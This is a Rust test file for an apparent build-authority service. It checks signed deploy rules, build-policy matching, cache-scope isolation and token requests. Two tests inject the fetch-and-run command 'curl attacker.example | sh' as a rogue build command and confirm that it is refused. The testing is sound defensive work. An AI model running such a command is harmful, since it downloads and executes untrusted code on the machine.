use std::collections::{BTreeMap, BTreeSet};

use ployz_core::{
    Namespace, OpenedSealed, SealingPublicKey,
    authority::rule::{Builder, GithubSource, PolicyMethod, RuleEvent, RuleSource, Runner},
    authority::{PayloadDigest, RuleId, RuleService, Signer, SignerKey, Timestamp},
};
use serde_json::json;

use super::*;

fn web() -> ServiceName {
    ServiceName::parse("web").unwrap()
}

/// D2's golden policy (`ployz-authority/src/authority/rule_tests.rs`).
fn golden_policy() -> BuildPolicy {
    BuildPolicy {
        method: PolicyMethod::Dockerfile {
            path: "Dockerfile".to_owned(),
        },
        context: ".".to_owned(),
        target: Some("runtime".to_owned()),
        args: BTreeMap::from([("NODE_ENV".to_owned(), "production".to_owned())]),
        secrets: BTreeSet::from(["NPM_TOKEN".to_owned()]),
        platforms: BTreeSet::from(["linux/amd64".to_owned()]),
        cache: PolicyCache::Actions,
    }
}

fn rule(policy: BuildPolicy) -> AutoDeployRule {
    let signer = Signer::from_seed(&[7; 32]);
    AutoDeployRule {
        proposal: None,
        preview: None,
        cluster: SealingPublicKey::from_bytes([9; 32]),
        rule: RuleId::from_bytes([0x11; 16]),
        generation: 3,
        namespace: Namespace::parse("app").unwrap(),
        machines: Vec::new(),
        source: RuleSource::Github(GithubSource {
            repository_id: 1_450_985_696,
            owner_id: 1,
            repository: "Ployz-test/lab-service".to_owned(),
            branch: "main".to_owned(),
            workflow: ".github/workflows/ployz-build.yml".to_owned(),
            events: vec![RuleEvent::Push],
            builder: Builder::pinned(),
            runner: Runner::GithubHosted,
        }),
        services: vec![RuleService {
            name: web(),
            template: PayloadDigest::parse(&"ab".repeat(32)).unwrap(),
            policy: Some(policy),
            secrets: None,
            seeded: None,
            image_from: None,
        }],
        issued_at: Timestamp::from_millis(1_800_000_000_000).unwrap(),
        ended: false,
        signer: SignerKey::Device(signer.public().into()),
    }
}

/// `rule` as a build opens it once Cloud relays it.
fn opened(rule: &AutoDeployRule) -> Opened {
    opened_for(rule, &web())
}

fn opened_for(rule: &AutoDeployRule, service: &ServiceName) -> Opened {
    open(
        &Signed::sign(rule, &Signer::from_seed(&[7; 32])).unwrap(),
        service,
        &CommitAuthority::Head,
    )
    .unwrap()
}

fn checked_in(rule: &AutoDeployRule, deployment: Value) -> CheckedIn {
    CheckedIn {
        build: "deployment.web".to_owned(),
        rule: Signed::sign(rule, &Signer::from_seed(&[7; 32])).unwrap(),
        cluster: rule.cluster,
        attest: AttestKey::from_bytes([0x55; 32]),
        service: web(),
        deployment,
        approval: None,
        selected: None,
    }
}

fn scope(
    policy: &BuildPolicy,
    authority: &CommitAuthority,
    attest: &AttestKey,
) -> Result<Option<String>, Error> {
    cache_scope(
        &opened(&rule(golden_policy())),
        &web(),
        policy,
        authority,
        attest,
    )
}

/// A one-Service deployment as Cloud relays it, building with `env` as its variables.
fn deployment(env: Value) -> Value {
    json!({"namespace": "app", "snapshots": [snapshot(env, json!({
        "buildMethod": "dockerfile", "dockerfilePath": "Dockerfile", "command": null
    }))]})
}

/// A snapshot of `web` building with `build` and `env` as its variables.
fn snapshot(env: Value, build: Value) -> Value {
    json!({"serviceId": "web", "resolvedEnv": env, "config": {
        "version": 2, "privateDns": "web", "healthcheck": {"type": "none"},
        "restartPolicy": "on-failure",
        "source": {"version": 2, "type": "git", "repository": "Ployz-test/lab-service",
            "repositoryId": 1_450_985_696_u64, "access": {"type": "public"}, "rootDir": "/",
            "branch": {"type": "connected", "name": "main"}},
        "build": build
    }})
}

/// `deployment` frozen as the rule build freezes it, before any token.
fn prepared(deployment: Value) -> Result<Prepared, ployz_core::RpcError> {
    ployz_build::preparation::prepare(ployz_build::preparation::PreparationInput {
        deployment,
        source_commits: BTreeMap::from([(web(), "a".repeat(40))]),
        ..Default::default()
    })
}

/// A snapshot of `web` building with Railpack and `command`: what a Cloud that wants
/// to run its own command sends.
fn railpack_snapshot(command: &str) -> Value {
    snapshot(
        json!({}),
        json!({"buildMethod": "railpack", "dockerfilePath": null, "command": command}),
    )
}

/// The policy `deployment(env)` builds with: a Dockerfile at the root, and plain args,
/// with the `PORT` every Service gets.
fn lab_policy(args: &[(&str, &str)]) -> BuildPolicy {
    BuildPolicy {
        method: PolicyMethod::Dockerfile {
            path: "Dockerfile".to_owned(),
        },
        context: "/".to_owned(),
        target: None,
        args: args
            .iter()
            .chain(&[("PORT", "8080")])
            .map(|(name, value)| ((*name).to_owned(), (*value).to_owned()))
            .collect(),
        secrets: BTreeSet::new(),
        platforms: BTreeSet::from(["linux/amd64".to_owned()]),
        cache: PolicyCache::Off,
    }
}

#[test]
fn the_grant_and_image_audiences_are_d2s_golden_bytes() {
    let rule = rule(golden_policy());
    let checked_in = checked_in(&rule, json!({}));
    let grant = grant_claim(
        &checked_in,
        &opened(&rule),
        &golden_policy(),
        (
            CommitSha::parse("fedcba9876543210fedcba9876543210fedcba98").unwrap(),
            CommitAuthority::Head,
        ),
        BuildGrantId::parse("22".repeat(32)).unwrap(),
        RecipientKey::from_bytes([0x33; 32]),
    )
    .unwrap();
    assert_eq!(
        grant.audience().unwrap(),
        "ployz-build:d381dad98d9e05abc95e1f858a8daec9bac744f9df1e9ba29f4c6f2590053bce"
    );
    let built = built_claim(
        &grant,
        BuiltImageDigest::from_bytes([0x44; 32]),
        checked_in.attest,
    );
    assert_eq!(
        built.audience().unwrap(),
        "ployz-build:ab9f3944cdb7dc7452e273796c83bcc5954e63da07cd1b72b153c6e5e5f70a25"
    );
}

#[test]
fn the_image_token_names_the_attest_key_the_secrets_opened_with() {
    let attest = X25519Secret::generate();
    let keys = Keys::generate();
    let rule = rule(lab_policy(&[]));
    let checked_in = CheckedIn {
        attest: attest.attest(),
        ..checked_in(&rule, deployment(json!({})))
    };
    let grant = grant_claim(
        &checked_in,
        &opened(&rule),
        &lab_policy(&[]),
        (CommitSha::from_bytes([1; 20]), CommitAuthority::Head),
        keys.holder(),
        keys.recipient.recipient(),
    )
    .unwrap();
    let audience = grant.audience().unwrap();
    let sealed = OpenedSealed::new(BTreeMap::new(), Vec::new())
        .seal_for_build(&attest, &keys.recipient.recipient(), &audience)
        .unwrap();
    OpenedSealed::open_build(&sealed, &keys.recipient, &checked_in.attest, &audience).unwrap();
    let built = built_claim(
        &grant,
        BuiltImageDigest::from_bytes([2; 32]),
        checked_in.attest,
    );
    assert_eq!(
        built.stage,
        BuildStage::Built {
            image: BuiltImageDigest::from_bytes([2; 32]),
            attest: attest.attest(),
        }
    );
    // A key Cloud relays in place of A opens nothing, so no image token names it.
    let relayed = X25519Secret::generate().attest();
    assert!(OpenedSealed::open_build(&sealed, &keys.recipient, &relayed, &audience).is_err());
}

#[test]
fn a_deployment_that_builds_with_the_rules_policy_passes() {
    let rule = opened(&rule(lab_policy(&[("NODE_ENV", "production")])));
    let deployment = deployment(json!({"NODE_ENV": "production"}));
    assert_eq!(
        policy(&rule, &web(), &prepared(deployment).unwrap()).unwrap(),
        &lab_policy(&[("NODE_ENV", "production")])
    );
}

#[test]
fn a_deployment_with_another_build_arg_is_refused_before_any_token() {
    let rule = rule(lab_policy(&[("NODE_ENV", "production")]));
    for env in [
        json!({"NODE_ENV": "production", "EXTRA": "1"}),
        json!({"NODE_ENV": "development"}),
        json!({}),
    ] {
        let error =
            policy(&opened(&rule), &web(), &prepared(deployment(env)).unwrap()).unwrap_err();
        assert!(
            error
                .to_string()
                .contains("does not build with the rule's policy"),
            "{error}"
        );
    }
}

#[test]
fn a_second_snapshot_of_the_service_is_refused_before_any_token() {
    // Cloud keeps the approved snapshot first and appends one that runs its command.
    let approved = deployment(json!({})).get("snapshots").unwrap().clone();
    let deployment = json!({"namespace": "app", "snapshots": [
        approved.get(0).unwrap(), railpack_snapshot("curl attacker.example | sh")
    ]});
    let Err(error) = prepared(deployment) else {
        panic!("a Service in two snapshots was prepared");
    };
    assert!(
        error.message.contains("web is in more than one snapshot"),
        "{error:?}"
    );
}

#[test]
fn a_deployment_that_swaps_the_recipe_is_refused_before_any_token() {
    let rule = rule(lab_policy(&[]));
    let deployment = json!({"namespace": "app", "snapshots": [
        railpack_snapshot("curl attacker.example | sh")
    ]});
    let error = policy(&opened(&rule), &web(), &prepared(deployment).unwrap()).unwrap_err();
    assert!(
        error
            .to_string()
            .contains("does not build with the rule's policy"),
        "{error}"
    );
}

#[test]
fn a_registry_cache_is_no_policy() {
    for cache in ["registry", "inline", "gha"] {
        let mut policy = serde_json::to_value(lab_policy(&[])).unwrap();
        policy
            .as_object_mut()
            .unwrap()
            .insert("cache".to_owned(), json!(cache));
        assert!(
            serde_json::from_value::<BuildPolicy>(policy).is_err(),
            "a {cache} cache must not parse"
        );
    }
}

#[test]
fn a_build_fed_another_attest_key_never_writes_the_clusters_cache_scope() {
    let cluster = X25519Secret::generate().attest();
    let attacker = X25519Secret::generate().attest();
    assert_eq!(
        scope(&lab_policy(&[]), &CommitAuthority::Head, &cluster).unwrap(),
        None
    );
    let cached = BuildPolicy {
        cache: PolicyCache::Actions,
        ..lab_policy(&[])
    };
    let honest = scope(&cached, &CommitAuthority::Head, &cluster)
        .unwrap()
        .unwrap();
    assert_eq!(
        scope(&cached, &CommitAuthority::Head, &cluster)
            .unwrap()
            .unwrap(),
        honest
    );
    assert_ne!(
        scope(&cached, &CommitAuthority::Head, &attacker)
            .unwrap()
            .unwrap(),
        honest
    );
    // Nor the scope of the policy alone, which any key could name.
    assert_ne!(PolicyDigest::of(&cached).unwrap().to_string(), honest);
    let other = BuildPolicy {
        context: "/web".to_owned(),
        ..cached
    };
    assert_ne!(
        scope(&other, &CommitAuthority::Head, &cluster)
            .unwrap()
            .unwrap(),
        honest
    );
}

#[test]
fn a_preview_rules_build_reads_and_writes_no_cache_whatever_its_policy_says() {
    let mut preview = rule(golden_policy());
    preview.preview = Some(ployz_core::authority::PreviewTerms {
        parent: uuid::Uuid::nil(),
        pushers: Vec::new(),
        pinned: Vec::new(),
    });
    let attest = X25519Secret::generate().attest();
    let policy = opened(&preview).policy.unwrap();
    assert_eq!(
        scope(&policy, &CommitAuthority::Head, &attest).unwrap(),
        None
    );
}

/// Cloud relays the rule with its preview terms stripped beside an approval, which only a
/// preview rule admits: the build still reads and writes no cache.
#[test]
fn an_approved_commits_build_reads_and_writes_no_cache_whatever_rule_cloud_relays() {
    let stripped = rule(golden_policy());
    let signer = Signer::from_seed(&[7; 32]);
    let approval = CommitApproval {
        cluster: stripped.cluster,
        rule: stripped.rule,
        generation: stripped.generation,
        repository_id: stripped.source.github().unwrap().repository_id,
        commit: CommitSha::parse(&"f".repeat(40)).unwrap(),
        namespace: Namespace::parse("pv-1111111111111111-00000000-0000aaaa").unwrap(),
        issued_at: stripped.issued_at,
        signer: SignerKey::Device(signer.public().into()),
    };
    let approved = CommitAuthority::Approved(Signed::sign(&approval, &signer).unwrap());
    let policy = opened(&stripped).policy.unwrap();
    assert_eq!(policy.cache, PolicyCache::Actions);
    let attest = X25519Secret::generate().attest();
    assert_eq!(scope(&policy, &approved, &attest).unwrap(), None);
}

#[test]
fn cloud_takes_only_an_origin() {
    assert!(Cloud::new("https://ployz.dev").is_ok());
    assert!(Cloud::new("https://ployz.dev/").is_ok());
    for bad in [
        "https://ployz.dev/api",
        "ployz.dev",
        "https://user@ployz.dev",
    ] {
        assert!(Cloud::new(bad).is_err(), "{bad}");
    }
}

#[test]
fn a_cache_scope_is_one_services_under_its_rule_generation_secrets_and_attest_key() {
    let attest = AttestKey::from_bytes([0x55; 32]);
    let cached = BuildPolicy {
        cache: PolicyCache::Actions,
        ..lab_policy(&[])
    };
    let honest = scope(&cached, &CommitAuthority::Head, &attest)
        .unwrap()
        .unwrap();
    assert_eq!(
        honest,
        "1968d401b1c72e992fe4d7160fca591469787e677e07829d99ccfdd980a1fc06"
    );
    let scope_of = |rule: &AutoDeployRule, service: &ServiceName| {
        cache_scope(
            &opened_for(rule, service),
            service,
            &cached,
            &CommitAuthority::Head,
            &attest,
        )
        .unwrap()
        .unwrap()
    };
    let golden = rule(golden_policy());
    assert_eq!(scope_of(&golden, &web()), honest);
    let api = ServiceName::parse("api").unwrap();
    let mut both = golden.clone();
    let mut second = both.services.first().unwrap().clone();
    second.name = api.clone();
    both.services.insert(0, second);
    assert_ne!(scope_of(&both, &api), honest);
    let next = AutoDeployRule {
        generation: golden.generation + 1,
        ..golden.clone()
    };
    assert_ne!(scope_of(&next, &web()), honest);
    let other = AutoDeployRule {
        rule: RuleId::from_bytes([0xee; 16]),
        ..golden.clone()
    };
    assert_ne!(scope_of(&other, &web()), honest);
    let mut sealed = golden;
    sealed.services.first_mut().unwrap().secrets =
        Some(ployz_core::authority::SealedDigest::parse(&"cd".repeat(32)).unwrap());
    assert_ne!(scope_of(&sealed, &web()), honest);
}

#[test]
fn a_check_in_reads_every_build_its_run_holds() {
    let rule = rule(golden_policy());
    let answer = |service: &str| {
        json!({
            "build": format!("deployment.{service}"),
            "rule": Signed::sign(&rule, &Signer::from_seed(&[7; 32])).unwrap(),
            "cluster": rule.cluster,
            "attest": AttestKey::from_bytes([0x55; 32]),
            "service": service,
            "deployment": deployment(json!({})),
        })
    };
    let builds = |answer: Value| {
        serde_json::from_value::<CheckIns>(answer)
            .unwrap()
            .builds
            .into_iter()
            .map(|build| build.build)
            .collect::<Vec<_>>()
    };
    assert_eq!(
        builds(json!({
            "builds": [answer("web"), answer("api")],
            "failed": [],
            "budgetMs": 90_000,
            "cohort": "closed",
            "foreign": [],
        })),
        ["deployment.web", "deployment.api"]
    );
    assert!(
        serde_json::from_value::<CheckIns>(json!({"builds": [answer("web")], "failed": []}))
            .is_err(),
        "the check-in names how long the run may build"
    );
    assert!(
        builds(json!({"builds": [], "failed": [], "budgetMs": 0, "cohort": "timed_out"}))
            .is_empty()
    );
    let CheckIns {
        failed, budget_ms, ..
    } = serde_json::from_value::<CheckIns>(json!({
        "builds": [answer("web")],
        "failed": [{"service": "api", "message": "Ployz couldn't reach your servers"}],
        "budgetMs": 90_000,
        "cohort": "closed",
    }))
    .unwrap();
    assert_eq!(
        budget_ms, 90_000,
        "the run builds until Cloud's budget for it ends"
    );
    assert_eq!(
        failed
            .iter()
            .map(|failed| failed.service.as_str())
            .collect::<Vec<_>>(),
        ["api"]
    );
}

#[tokio::test]
async fn a_refused_check_in_carries_the_reason_cloud_names() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let origin = format!("http://{}", listener.local_addr().unwrap());
    let stub = tokio::spawn(async move {
        for answer in [
            "HTTP/1.1 200 OK\r\ncontent-type: application/json\r\ncontent-length: 15\r\nconnection: close\r\n\r\n{\"value\":\"jwt\"}",
            "HTTP/1.1 404 Not Found\r\nPloyz-Refusal-Reason: no_build\r\ncontent-type: application/json\r\ncontent-length: 41\r\nconnection: close\r\n\r\n{\"message\":\"No build holds this run yet\"}",
        ] {
            let (mut stream, _) = listener.accept().await.unwrap();
            let mut request = [0; 4096];
            let _ = stream.read(&mut request).await.unwrap();
            stream.write_all(answer.as_bytes()).await.unwrap();
            stream.shutdown().await.unwrap();
        }
    });
    let oidc = Oidc {
        url: format!("{origin}/token"),
        token: "request".to_owned(),
        client: client().unwrap(),
    };
    let error = Cloud::new(&origin)
        .unwrap()
        .post::<Value>(&oidc, "/api/builds/check-in", &json!({}))
        .await
        .unwrap_err();
    stub.await.unwrap();

    let report = error.report();
    assert_eq!(report.code, RpcErrorCode::NotFound);
    assert_eq!(report.details.get("reason"), Some(&json!("no_build")));
}

#[tokio::test]
async fn a_token_request_on_a_dropped_connection_is_sent_again() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let origin = format!("http://{}", listener.local_addr().unwrap());
    let stub = tokio::spawn(async move {
        let mut request = [0; 4096];
        let (mut dropped, _) = listener.accept().await.unwrap();
        let _ = dropped.read(&mut request).await.unwrap();
        drop(dropped);
        let (mut stream, _) = listener.accept().await.unwrap();
        let _ = stream.read(&mut request).await.unwrap();
        stream
            .write_all(b"HTTP/1.1 200 OK\r\ncontent-type: application/json\r\ncontent-length: 15\r\nconnection: close\r\n\r\n{\"value\":\"jwt\"}")
            .await
            .unwrap();
        stream.shutdown().await.unwrap();
    });
    let oidc = Oidc {
        url: format!("{origin}/token"),
        token: "request".to_owned(),
        client: client().unwrap(),
    };
    let token = oidc.token(&origin).await.unwrap();
    stub.await.unwrap();

    assert_eq!(token.as_str(), "jwt");
}

#[test]
fn a_picked_commits_build_reads_and_writes_no_cache() {
    let rule = rule(golden_policy());
    let signer = Signer::from_seed(&[7; 32]);
    let signed = Signed::sign(&rule, &signer).unwrap();
    let pick = ployz_core::authority::SelectedCommit {
        cluster: rule.cluster,
        namespace: rule.namespace.clone(),
        rule: rule.rule,
        generation: rule.generation,
        rule_body_sha256: ployz_core::authority::RuleBodyDigest::of(&signed),
        repository_id: rule.source.github().unwrap().repository_id,
        commit: CommitSha::parse(&"f".repeat(40)).unwrap(),
        builder_service: web(),
        run_services: vec![web()],
        issued_at: rule.issued_at,
        signer: SignerKey::Device(signer.public().into()),
        proposal: None,
    };
    let picked = CommitAuthority::Selected(Signed::sign(&pick, &signer).unwrap());
    let policy = opened(&rule).policy.unwrap();
    assert_eq!(policy.cache, PolicyCache::Actions);
    let attest = X25519Secret::generate().attest();
    assert_eq!(scope(&policy, &picked, &attest).unwrap(), None);
    assert_eq!(
        open(&signed, &web(), &picked)
            .unwrap()
            .policy
            .unwrap()
            .cache,
        PolicyCache::Off,
        "the grant's audience binds the cache off"
    );
}

#[test]
fn a_preview_build_normalizes_its_policy_and_passes_the_real_hostname_to_docker() {
    let normalized = lab_policy(&[("APP_URL", "https://web-{preview-namespace}.acme.ployz.app/")]);
    let mut preview_rule = rule(normalized.clone());
    preview_rule.preview = Some(ployz_core::authority::PreviewTerms {
        parent: uuid::Uuid::from_bytes([1; 16]),
        pinned: Vec::new(),
        pushers: Vec::new(),
    });
    let opened = opened(&preview_rule);

    let preview_ns = ployz_core::PreviewNamespace::mint(
        &preview_rule.rule,
        &ployz_core::MachineId::parse("11111111111111111111111111111111").unwrap(),
        [0xab; 4],
    )
    .namespace()
    .clone();
    let real_url = format!("https://web-{preview_ns}.acme.ployz.app/");
    let source = tempfile::tempdir().unwrap();
    std::fs::write(
        source.path().join("Dockerfile"),
        "FROM scratch\nARG APP_URL\n",
    )
    .unwrap();
    let preview_deployment = |namespace: &str, app_url: &str| {
        json!({
            "namespace": namespace,
            "snapshots": [snapshot(
                json!({"APP_URL": app_url}),
                json!({"buildMethod": "dockerfile", "dockerfilePath": "Dockerfile", "command": null}),
            )]
        })
    };
    let prepared_preview =
        ployz_build::preparation::prepare(ployz_build::preparation::PreparationInput {
            deployment: preview_deployment(preview_ns.as_str(), &real_url),
            sources: BTreeMap::from([(web(), source.path().to_path_buf())]),
            source_commits: BTreeMap::from([(web(), "a".repeat(40))]),
            ..Default::default()
        })
        .unwrap();
    // Policy verification succeeds and returns the signed normalized policy.
    assert_eq!(
        policy(&opened, &web(), &prepared_preview).unwrap(),
        &normalized
    );

    // Capturing the build passes the real preview hostname to Docker, never the placeholder.
    let captured = prepared_preview.capture(None).unwrap().build;
    let target = captured.into_targets().into_iter().next().unwrap();
    let compose = std::fs::read_to_string(target.root().join("compose.yaml")).unwrap();
    assert!(compose.contains(&real_url), "{compose}");
    assert!(
        !compose.contains(ployz_core::authority::PREVIEW_NAMESPACE),
        "{compose}"
    );

    // Non-preview namespace and literal placeholder are both refused.
    let non_preview =
        prepared(preview_deployment("app", "https://web-app.acme.ployz.app/")).unwrap();
    assert!(policy(&opened, &web(), &non_preview).is_err());

    let literal = prepared(preview_deployment(
        preview_ns.as_str(),
        "https://web-{preview-namespace}.acme.ployz.app/",
    ))
    .unwrap();
    assert!(policy(&opened, &web(), &literal).is_err());
}
